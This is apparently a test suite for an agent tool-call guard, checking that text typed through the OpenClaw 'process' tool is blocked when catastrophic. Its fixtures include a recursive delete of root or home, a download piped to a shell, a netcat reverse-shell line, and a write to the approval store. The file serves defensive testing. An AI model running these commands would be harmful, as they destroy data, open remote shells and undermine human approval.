/**
 * Text typed through the OpenClaw `process` tool gets one catastrophic check,
 * for an accepted call and for a rejected call that would otherwise be held:
 * the same text gives the same block. Any other text leaves the approval hold
 * in place, and a call that is a block already keeps that block. The check is
 * not part of the time the scripts of a call have.
 *
 * Fixtures are text. Nothing in them is ever run.
 */
import { afterEach, beforeEach, describe, expect, it } from '@jest/globals';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { __furtherJudgingForTest, evaluateToolCall, type ToolGuardVerdict } from '../tool-action-guard.js';
import { createInterceptor, DEFAULT_CONFIG } from '../../../../plugins/openclaw/interceptor.js';
import { FROZEN_CORPUS } from './fixtures/adr002/index.js';

const words = (...w: string[]): string => w.join(' ');
const KEYS = ['data', 'text', 'literal'];
const VERBS = ['write', 'send-keys', 'submit', 'paste', 'kill', 'clear', 'remove', 'poll', 'log', 'list', 'other'];
const call = (action: string, fields: Record<string, unknown>) => ({ action, sessionId: 's1', ...fields });
const judge = (action: string, fields: Record<string, unknown>) => evaluateToolCall('process', call(action, fields));

/** Corpus commands that are a block when an accepted call types them. */
const BLOCKED = [...new Set(FROZEN_CORPUS.map(f => f.args?.command))]
  .filter((c): c is string => typeof c === 'string' && c.length < 2_000 && judge('write', { data: c }).decision === 'block');
const row = (id: string) => FROZEN_CORPUS.find(f => f.id === id)?.args?.command as string;
const WIPE = row('504/leading-backslash-control');
const FETCH = row('629/fetch-to-shell-control');
/** Its program is only known with the values of its variables. */
const FILLED = row('504/verb-from-assigned-values');
const ORDINARY = words('su' + 'do', 'systemctl', 'stop', 'nginx');
const PROMPT_ONLY = words('n' + 'c', '-e', '/bin/sh', 'h', '4444');
const FLOOR = words('echo {} >>', '~/.shieldcortex/approvals/guard-readiness-transitions.jsonl');

/** What makes the input of a call rejected. */
const REJECTED: Array<[name: string, fields: Record<string, unknown>]> = [
  ['a command field', { command: 'ls' }],
  ['a field of another tool', { url: 'https://x.example' }],
  ['a field of the wrong type', { timeout: 'x' }],
];

it('the fixtures: a set of blocked texts, and three that are not', () => {
  expect(BLOCKED.length).toBeGreaterThan(5);
  expect(BLOCKED).toContain(WIPE);
  expect(BLOCKED).toContain(FILLED);
  // Named here, so a pattern that no longer blocks shows in this suite too.
  expect(judge('write', { data: WIPE }).signals).toEqual(['write-content-catastrophic', 'recursive-force-delete', 'delete-root-or-home']);
  expect(judge('write', { data: FETCH }).signals).toEqual(['write-content-catastrophic', 'pipe-download-to-shell']);
  for (const text of [ORDINARY, PROMPT_ONLY, FLOOR]) expect(judge('write', { data: text }).decision).toBe('require_approval');
});

describe.each(REJECTED)('a call rejected for %s', (_name, stray) => {
  it.each(KEYS)('%s: the block is the one of the accepted call', (key) => {
    for (const text of BLOCKED) {
      const accepted = judge('write', { [key]: text });
      expect({ s: accepted.severity, first: accepted.signals[0] }).toEqual({ s: 'catastrophic', first: 'write-content-catastrophic' });
      expect(accepted.reason).toMatch(new RegExp(`^OpenClaw process ${key} payload is a catastrophic command \\[rule: `));
      const rejected = judge('write', { [key]: text, ...stray });
      if (text !== FILLED) { expect(rejected).toEqual(accepted); continue; }
      // Blocked in the second judgement, which keeps the names of the first one: those
      // of an accepted call and of a rejected one differ, the block doesn't.
      const block = ({ decision, severity, action, reason, signals }: ToolGuardVerdict) => ({ decision, severity, action, reason, signals: signals.slice(0, 3) });
      expect(block(rejected)).toEqual(block(accepted));
      expect(accepted.signals.slice(3)).toEqual(['openclaw-process-mutate']);
      expect(rejected.signals.slice(3)).toEqual(judge('write', { [key]: 'ls', ...stray }).signals);
    }
  });

  it('the same for every verb', () => {
    for (const verb of VERBS) {
      const accepted = judge(verb, { data: WIPE });
      expect({ verb, d: accepted.decision }).toEqual({ verb, d: 'block' });
      expect(judge(verb, { data: WIPE, ...stray })).toEqual(accepted);
    }
  });

  it('any other text keeps the approval hold, with the signals that make release harder', () => {
    for (const key of KEYS) {
      const alone = judge('write', { [key]: 'ls', ...stray });
      expect({ d: alone.decision, s: alone.severity, a: alone.action, first: alone.signals[0] })
        .toEqual({ d: 'require_approval', s: 'dangerous', a: 'invalid_tool_input', first: 'invalid-tool-input' });
      expect(judge('write', { [key]: ORDINARY, ...stray })).toEqual(alone);
      expect(judge('write', { [key]: PROMPT_ONLY, ...stray }).signals).toEqual([...alone.signals, 'reverse-shell']);
      expect(judge('write', { [key]: FLOOR, ...stray }).signals).toEqual([...alone.signals, 'touch-approval-store']);
    }
  });
});

it('the other names of the native tool', () => {
  for (const tool of ['gateway_process', 'openclawgateway_process', ' Process ']) {
    const accepted = evaluateToolCall(tool, call('write', { data: WIPE }));
    expect({ tool, d: accepted.decision }).toEqual({ tool, d: 'block' });
    expect(evaluateToolCall(tool, call('write', { data: WIPE, command: 'ls' }))).toEqual(accepted);
  }
});

it('a call that is a block for its command keeps that block', () => {
  const alone = judge('write', { command: FETCH });
  expect({ d: alone.decision, signals: alone.signals }).toEqual({ d: 'block', signals: ['pipe-download-to-shell'] });
  for (const data of ['ls', ORDINARY, WIPE]) expect(judge('write', { command: FETCH, data })).toEqual(alone);
});

describe('what the check does not read', () => {
  it('a text field that is not a string', () => {
    for (const more of [{}, { command: 'ls' }]) {
      for (const key of KEYS) {
        for (const value of [[WIPE], { a: WIPE }, 5]) {
          expect(judge('write', { [key]: value, ...more })).toEqual(judge('write', { [key]: 'ls', ...more }));
        }
      }
      // A string beside it is read.
      expect(judge('write', { data: [WIPE], text: WIPE, ...more }).decision).toBe('block');
    }
  });

  it('any other field, and any other tool', () => {
    const v = judge('write', { data: 'ls', content: WIPE });
    expect({ d: v.decision, a: v.action }).toEqual({ d: 'require_approval', a: 'invalid_tool_input' });
    const other = evaluateToolCall('mcp__host__process', call('write', { data: WIPE, command: 'ls' }));
    expect(other.signals).not.toContain('write-content-catastrophic');
  });

  it('a rejected call of another tool whose name contains `process`', () => {
    for (const tool of ['mcp__host__process', 'background_process', 'functions.process']) {
      const held = evaluateToolCall(tool, call('write', { data: 'ls', command: 5 }));
      expect({ tool, d: held.decision, a: held.action }).toEqual({ tool, d: 'require_approval', a: 'invalid_tool_input' });
      expect(evaluateToolCall(tool, call('write', { data: WIPE, command: 5 }))).toEqual(held);
    }
  });
});

describe('beside scripts, with a clock set by the test', () => {
  const realNow = __furtherJudgingForTest.now;
  let clock = 0;
  let evaluations = 0;
  beforeEach(() => {
    clock = 0;
    evaluations = 0;
    __furtherJudgingForTest.now = () => clock;
  });
  afterEach(() => { __furtherJudgingForTest.now = realNow; delete __furtherJudgingForTest.evaluated; });

  const run = words(...Array.from({ length: 12 }, (_, n) => `bash ./s${n}.sh;`));
  const withScripts = (typed: Record<string, unknown>, perEvaluation: number): ToolGuardVerdict => {
    clock = 0;
    evaluations = 0;
    __furtherJudgingForTest.evaluated = () => { evaluations += 1; clock += perEvaluation; };
    return evaluateToolCall('process', call('write', { command: run, ...typed }), undefined, { resolveScriptSource: () => 'echo ok' });
  };

  it('the block stands when the time of the scripts has run out', () => {
    const held = withScripts({ data: 'ls' }, 5_000);
    expect(held.signals).toContain('script-check-time-limit');
    const v = withScripts({ data: WIPE }, 5_000);
    const accepted = judge('write', { data: WIPE });
    expect({ d: v.decision, s: v.severity, signals: v.signals, reason: v.reason })
      .toEqual({ d: 'block', s: 'catastrophic', signals: accepted.signals, reason: accepted.reason });
  });

  it('the check takes no evaluation from the scripts', () => {
    const alone = withScripts({}, 600);
    expect(alone.signals).toEqual(['invalid-tool-input', 'unknown-keys']);
    expect(evaluations).toBe(2);
    expect(withScripts({ data: WIPE }, 600).decision).toBe('block');
    expect(evaluations).toBe(2);
  });
});

describe('on the hosts', () => {
  const repo = resolve(dirname(fileURLToPath(import.meta.url)), '..', '..', '..', '..');
  const HOOK = join(repo, 'scripts', 'pre-tool-hook.mjs');
  const LOOSE = { enabled: true, enforce: false, autoApprove: ['invalid-tool-input', 'write-content-catastrophic', ''] };
  const args = (data: string) => call('write', { data, command: 'ls' });
  let home: string;
  const saved = { HOME: process.env.HOME, SHIELDCORTEX_CONFIG_DIR: process.env.SHIELDCORTEX_CONFIG_DIR };

  beforeEach(() => {
    if (!existsSync(join(repo, 'dist', 'defence', 'iron-dome', 'tool-action-guard.js'))) {
      throw new Error('dist is missing: run npm run build:ts first');
    }
    home = mkdtempSync(join(tmpdir(), 'sc-typed-text-'));
    mkdirSync(join(home, '.shieldcortex'));
    process.env.HOME = home;
    process.env.SHIELDCORTEX_CONFIG_DIR = join(home, '.shieldcortex');
  });
  afterEach(() => {
    for (const [k, v] of Object.entries(saved)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
    rmSync(home, { recursive: true, force: true });
  });

  it('the built hook denies the blocked text and asks about ordinary text', () => {
    writeFileSync(join(home, '.shieldcortex', 'config.json'), JSON.stringify({ actionGuard: LOOSE }));
    const env: NodeJS.ProcessEnv = { ...process.env };
    for (const key of Object.keys(env)) if (key.startsWith('SHIELDCORTEX_')) delete env[key];
    Object.assign(env, { HOME: home, USERPROFILE: home, SHIELDCORTEX_CONFIG_DIR: join(home, '.shieldcortex') });
    const decide = (data: string): unknown => {
      const run = spawnSync(process.execPath, [HOOK], {
        input: JSON.stringify({
          session_id: 'typed-text', cwd: home, hook_event_name: 'PreToolUse', permission_mode: 'default',
          tool_name: 'process', tool_input: args(data),
        }),
        env, encoding: 'utf8', timeout: 30_000,
      });
      expect(run.status).toBe(0);
      return run.stdout.trim() ? JSON.parse(run.stdout).hookSpecificOutput.permissionDecision : 'none';
    };
    expect({ blocked: decide(WIPE), ordinary: decide(ORDINARY) }).toEqual({ blocked: 'deny', ordinary: 'ask' });
  }, 60_000);

  it('the OpenClaw interceptor refuses the blocked text without a card and shows a card for ordinary text', async () => {
    const decide = async (data: string): Promise<{ cards: number; ran: boolean; refused?: boolean }> => {
      let cards = 0;
      const interceptor = createInterceptor(
        { ...DEFAULT_CONFIG, actionGuard: LOOSE, logger: { info: () => {}, warn: () => {} } } as never,
        (() => ({
          allowed: true, firewall: { result: 'ALLOW', reason: '', threatIndicators: [], anomalyScore: 0, blockedPatterns: [] },
          trust: { score: 0.5 }, sensitivity: { level: 'INTERNAL' }, fragmentation: null, auditId: 1,
        })) as never,
        { evaluateToolCall: (tool, a, config, options) => evaluateToolCall(tool, a, config as never, options) },
      );
      try {
        await interceptor.handleToolCall({
          toolName: 'process', arguments: args(data), requireApproval: async () => { cards += 1; return true; },
        } as never);
        return { cards, ran: true };
      } catch (err) {
        return { cards, ran: false, refused: (err as Error).message.startsWith('ShieldCortex: tool call blocked') };
      }
    };
    expect(await decide(WIPE)).toEqual({ cards: 0, ran: false, refused: true });
    expect(await decide(ORDINARY)).toEqual({ cards: 1, ran: true });
  });

  it('the OpenClaw log, denial and cards of a blocked call do not carry the typed text', async () => {
    const MARK = 'made-up-token-0000';
    const typed = FETCH.replace('https://', `https://user:${MARK}@`);
    // The control: the text is in the verdict itself.
    expect(judge('write', { data: typed }).reason).toContain(MARK);
    const outputs = async (toolName: string, fields: Record<string, unknown>) => {
      const cards: string[] = [];
      const log: string[] = [];
      let denial = '';
      const interceptor = createInterceptor(
        { ...DEFAULT_CONFIG, actionGuard: LOOSE, logger: { info: (m: string) => log.push(m), warn: (m: string) => log.push(m) } } as never,
        (() => ({
          allowed: true, firewall: { result: 'ALLOW', reason: '', threatIndicators: [], anomalyScore: 0, blockedPatterns: [] },
          trust: { score: 0.5 }, sensitivity: { level: 'INTERNAL' }, fragmentation: null, auditId: 1,
        })) as never,
        { evaluateToolCall: (tool, a, config, options) => evaluateToolCall(tool, a, config as never, options) },
      );
      try {
        await interceptor.handleToolCall({
          toolName, arguments: call('write', fields),
          requireApproval: async (...card: unknown[]) => { cards.push(JSON.stringify(card)); return false; },
        } as never);
      } catch (err) {
        denial = (err as Error).message;
      }
      return { cards, log: log.filter(m => m.includes('action-guard BLOCKED')), denial, all: [...cards, ...log, denial].join('\n') };
    };
    const wording = 'text typed through the OpenClaw process tool is a catastrophic command [rule: write-content-catastrophic, pipe-download-to-shell]';
    for (const tool of ['process', 'gateway_process', 'openclawgateway_process', ' Process ']) {
      for (const key of KEYS) {
        for (const stray of [{}, ...REJECTED.map(([, fields]) => fields)]) {
          const out = await outputs(tool, { [key]: typed, ...stray });
          expect(out.denial).toBe(`ShieldCortex: tool call blocked — ${wording}`);
          expect(out.log).toEqual([`[shieldcortex] action-guard BLOCKED ${tool}: ${wording} [write-content-catastrophic, pipe-download-to-shell]`]);
          expect(out.cards).toEqual([]);
          expect(out.all).not.toContain(MARK);
        }
      }
    }
    // Blocked for its command: the reason is the one of the command.
    const other = await outputs('process', { data: typed, command: WIPE });
    expect(other.denial).toBe(`ShieldCortex: tool call blocked — ${judge('write', { command: WIPE }).reason}`);
    expect(other.log).toHaveLength(1);
    expect(other.all).not.toContain(MARK);
  });
});
